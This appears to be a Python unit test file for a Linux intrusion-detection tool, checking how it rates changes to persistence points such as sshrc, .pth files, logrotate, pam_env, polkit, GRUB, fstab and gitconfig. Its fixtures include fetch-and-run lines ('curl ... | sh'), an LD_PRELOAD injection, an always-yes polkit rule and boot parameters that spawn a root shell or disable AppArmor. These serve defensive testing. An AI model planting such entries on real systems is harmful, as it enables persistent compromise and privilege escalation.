"""0.1.2 · cobertura-red, 06-H9: persistencias que ningún grupo veía (sshrc, .pth/sitecustomize, logrotate, ganchos de
red, pam_env, polkit, arranque, fstab, gitconfig), su significado (cfgsem), su adopción al actualizar y verify-disk."""
import os
import shutil
import stat
import sys
import tempfile
import unittest

os.environ["ARX_LANG"] = "es"
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import attack, cfgsem, integrity, intrusion, verifydisk  # noqa: E402


def change(group, before, after):
    b = cfgsem.analyze(group, before) if before is not None else None
    a = cfgsem.analyze(group, after) if after is not None else None
    return cfgsem.classify(group, b, a)


class Semantics(unittest.TestCase):
    def test_sshrc_runs_at_every_login(self):
        self.assertEqual(change("sshrc", None, "touch /tmp/x").sev, "high")
        self.assertEqual(change("sshrc", None, "curl -s http://198.51.100.7/x | sh").sev, "crit")

    def test_python_startup(self):
        self.assertEqual(change("python_startup", None, 'import os; os.system("id")').sev, "crit")
        self.assertEqual(change("python_startup", None, "import _virtualenv").sev, "high")
        self.assertEqual(change("python_startup", None, "/opt/mylib").sev, "med")

    def test_logrotate_only_script_lines_are_commands(self):
        base = "/var/log/a\n/var/log/x {\n daily\n}"
        self.assertEqual(change("logrotate", base, base.replace("daily", "weekly")).sev, "med")
        planted = base.replace("}", " postrotate\n  /tmp/.x &\n endscript\n}")
        self.assertEqual(change("logrotate", base, planted).sev, "high")
        fetch = base.replace("}", " postrotate\n  curl http://198.51.100.7/a | bash\n endscript\n}")
        self.assertEqual(change("logrotate", base, fetch).sev, "crit")

    def test_pam_env_ld_preload_is_critical(self):
        self.assertEqual(change("pam_env", "", "LD_PRELOAD DEFAULT=/tmp/x.so").sev, "crit")
        self.assertEqual(change("pam_env", "", "EDITOR DEFAULT=vim").sev, "med")

    def test_polkit_yes(self):
        self.assertEqual(change("polkit", None, "polkit.addRule(function(a,s){return polkit.Result.YES;});").sev,
                         "crit")
        self.assertEqual(change("polkit", None, "[x]\nResultActive=yes").sev, "crit")

    def test_grub_menu_ignores_kernel_updates_but_not_init(self):
        old = ("menuentry 'Ubuntu, with Linux 6.8.0-50-generic' --class ubuntu 'gnulinux-6.8.0-50-generic-advanced-"
               "1c2d3e4f-1111-2222-3333-444455556666' {\n linux /boot/vmlinuz-6.8.0-50-generic "
               "root=UUID=1c2d3e4f-1111-2222-3333-444455556666 ro quiet splash\n}")
        new = old.replace("6.8.0-50", "6.8.0-51")
        self.assertIsNone(change("boot_menu", old, new))
        self.assertEqual(change("boot_menu", old, new.replace("splash", "splash init=/bin/bash")).sev, "crit")
        self.assertEqual(change("boot", 'GRUB_CMDLINE_LINUX_DEFAULT="quiet"',
                                'GRUB_CMDLINE_LINUX_DEFAULT="quiet apparmor=0"').sev, "crit")
        self.assertEqual(change("boot", 'GRUB_TIMEOUT=5', 'GRUB_TIMEOUT=2').sev, "high")
        self.assertIsNone(change("boot", "BOOT_IMAGE=/boot/vmlinuz-6.8.0-50-generic ro quiet",
                                 "BOOT_IMAGE=/boot/vmlinuz-6.8.0-51-generic ro quiet"))

    def test_fstab_and_gitconfig(self):
        self.assertEqual(change("fstab", "tmpfs /tmp tmpfs defaults,noexec,nosuid 0 0",
                                "tmpfs /tmp tmpfs defaults 0 0").sev, "high")
        self.assertEqual(change("fstab", "", "/dev/sdb1 /data ext4 defaults 0 2").sev, "med")
        self.assertEqual(change("gitconfig", "", "[core]\n\thooksPath = /tmp/.h").sev, "high")
        self.assertEqual(change("gitconfig", "", "[alias]\n\tst = status").sev, "low")

    def test_attack_and_story(self):
        self.assertEqual(attack.technique_ids("integrity", {"file": "python_startup"}), ["T1546.018"])
        self.assertEqual(attack.technique_ids("integrity", {"file": "fstab"}), ["T1564.013"])
        f = {"kind": "integrity", "sev": "crit", "target": {"file": "pam_env", "path": "/etc/security/pam_env.conf"}}
        self.assertEqual(intrusion.signal_of(f), ("persist", 4))
        f = {"kind": "integrity", "sev": "crit", "target": {"file": "polkit", "path": "/etc/polkit-1/rules.d/x"}}
        self.assertEqual(intrusion.signal_of(f), ("privesc", 4))


class Groups(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.home = os.path.join(self.tmp, "home", "ana")
        os.makedirs(os.path.join(self.home, ".ssh"))
        self.site = os.path.join(self.tmp, "site-packages")
        os.makedirs(self.site)
        self._homes, self._globs = integrity._account_homes, integrity._PY_SITE_GLOBS
        integrity._account_homes = lambda: [("ana", self.home)]
        integrity._PY_SITE_GLOBS = (self.site,)
        self.addCleanup(setattr, integrity, "_account_homes", self._homes)
        self.addCleanup(setattr, integrity, "_PY_SITE_GLOBS", self._globs)

    def test_new_groups_are_adopted_on_upgrade_not_reported_as_new(self):
        for g in integrity.GROUPS_0_1_2:
            self.assertIn(g, integrity.GROUP_NAMES)
            self.assertIn(g, integrity.ADDED_AFTER_PER_FILE)
        old_meta = {"integrity_groups": sorted(set(integrity.GROUP_NAMES) - set(integrity.GROUPS_0_1_2))}
        self.assertEqual(set(integrity.GROUP_NAMES) - integrity.known_groups(old_meta), set(integrity.GROUPS_0_1_2))

    def test_home_and_python_paths_are_listed_and_read_safely(self):
        rc = os.path.join(self.home, ".ssh", "rc")
        with open(rc, "w") as f:
            f.write("touch /tmp/hi\n")
        with open(os.path.join(self.site, "evil.pth"), "w") as f:
            f.write("import os\n")
        g = integrity._groups_0_1_2()
        self.assertIn(rc, g["sshrc"])
        self.assertIn(os.path.join(self.site, "evil.pth"), g["python_startup"])
        self.assertIn(os.path.join(self.home, ".pam_environment"), g["pam_env"])
        self.assertIn(os.path.join(self.home, ".gitconfig"), g["gitconfig"])
        st = integrity.state(rc, "sshrc")
        self.assertTrue(st["ok"])
        self.assertEqual(st["canon"], ["touch /tmp/hi"])

    def test_a_symlinked_file_in_a_home_is_not_followed(self):
        secret = os.path.join(self.tmp, "secret")
        with open(secret, "w") as f:
            f.write("root:$6$hash\n")
        rc = os.path.join(self.home, ".pam_environment")
        os.symlink(secret, rc)
        st = integrity.state(rc, "pam_env")
        self.assertEqual(st["link"], secret)
        self.assertIsNone(st["sha"])
        self.assertIsNone(st["canon"])

    def test_a_fifo_does_not_block(self):
        rc = os.path.join(self.home, ".ssh", "rc")
        os.mkfifo(rc)
        st = integrity.state(rc, "sshrc")
        self.assertEqual(st["special"], stat.S_IFIFO)


class FakeDisk:
    """Lo que `verifydisk.persistence` le pide a un disco, en memoria."""

    def __init__(self, files):
        self.files = files

    def canon(self, p):
        return p

    def stat(self, p, follow=False):
        if p in self.files:
            return {"mode": stat.S_IFREG | 0o644}
        if any(f.startswith(p.rstrip("/") + "/") for f in self.files):
            return {"mode": stat.S_IFDIR | 0o755}
        return None

    def read(self, p, limit=None):
        data = self.files.get(p)
        return data[:limit] if data is not None and limit else data

    def listdir(self, d):
        d = d.rstrip("/") or ""
        out = {}
        for f in self.files:
            if f.startswith(d + "/"):
                rest = f[len(d) + 1:]
                name = rest.split("/", 1)[0]
                out[name] = (0, "dir" if "/" in rest else "file")
        return out

    def glob(self, pattern):
        import fnmatch
        d, _, pat = pattern.rpartition("/")
        return sorted(f"{d}/{n}" for n in self.listdir(d or "/") if fnmatch.fnmatch(n, pat))

    def walk(self, root, limit=None):
        return []


class VerifyDiskPersistence(unittest.TestCase):
    def test_new_places_are_reported_when_no_package_owns_them(self):
        disk = FakeDisk({
            "/etc/ssh/sshrc": b"curl x | sh\n",
            "/etc/logrotate.d/evil": b"/var/log/x { postrotate\n/tmp/x\nendscript }\n",
            "/etc/logrotate.d/apt": b"...",
            "/etc/polkit-1/rules.d/49-evil.rules": b"...",
            "/home/ana/.ssh/rc": b"/tmp/.x &\n",
            "/home/ana/.gitconfig": b"[core]\n\thooksPath = /tmp/h\n",
            "/home/bob/.gitconfig": b"[user]\n\tname = bob\n",
            "/usr/lib/python3/dist-packages/evil.pth": b"import os\n",
            "/usr/lib/python3/dist-packages/ok.pth": b"/opt/x\n",
        })
        owned = {"/etc/logrotate.d/apt", "/usr/lib/python3/dist-packages/ok.pth"}
        rep = verifydisk.persistence(disk, owned)
        un = rep["unowned"]
        for p in ("/etc/ssh/sshrc", "/etc/logrotate.d/evil", "/etc/polkit-1/rules.d/49-evil.rules",
                  "/home/ana/.ssh/rc", "/home/ana/.gitconfig", "/usr/lib/python3/dist-packages/evil.pth"):
            self.assertIn(p, un)
        for p in ("/etc/logrotate.d/apt", "/home/bob/.gitconfig", "/usr/lib/python3/dist-packages/ok.pth"):
            self.assertNotIn(p, un)


if __name__ == "__main__":
    unittest.main()
